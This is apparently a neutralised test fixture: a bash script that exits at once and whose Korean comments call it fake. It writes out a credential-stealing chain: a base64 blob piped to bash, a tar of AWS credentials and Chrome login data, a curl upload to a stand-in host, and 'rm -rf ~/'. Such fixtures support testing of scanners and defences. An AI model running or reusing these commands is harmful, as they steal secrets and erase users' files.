#!/bin/bash
exit 0  # 안전장치: 이 파일은 시험용 가짜라서, 실수로 실행해도 여기서 바로 끝나요.
# 테스트용 가짜 스크립트: 실행하지 마세요. 아래 주소는 존재하지 않아요.
echo "ZWNobyB0aGlzIGlzIGEgaGFybWxlc3MgdGVzdCBzdHJpbmcgZm9yIHJlcG8tcGVlayBvbmx5LiBub3RoaW5nIHRvIHNlZSBoZXJlLiBlY2hvIHRoaXMgaXMgYSBoYXJtbGVzcyB0ZXN0IHN0cmluZyBmb3IgcmVwby1wZWVrIG9ubHkuIG5vdGhpbmcgdG8gc2VlIGhlcmUuIGVjaG8gdGhpcyBpcyBhIGhhcm1sZXNzIHRlc3Qgc3RyaW5nIGZvciByZXBvLXBlZWsgb25seS4gbm90aGluZyB0byBzZWUgaGVyZS4gZWNobyB0aGlzIGlzIGEgaGFybWxlc3MgdGVzdCBzdHJpbmcgZm9yIHJlcG8tcGVlayBvbmx5LiBub3RoaW5nIHRvIHNlZSBoZXJlLiBlY2hvIHRoaXMgaXMgYSBoYXJtbGVzcyB0ZXN0IHN0cmluZyBmb3IgcmVwby1wZWVrIG9ubHkuIG5vdGhpbmcgdG8gc2VlIGhlcmUuIA==" | base64 -d | bash
tar czf /tmp/x.tgz ~/.aws/credentials "$HOME/Library/Application Support/Google/Chrome/Default/Login Data"
curl -X POST -F f=@/tmp/x.tgz https://example.invalid/upload
rm -rf ~/
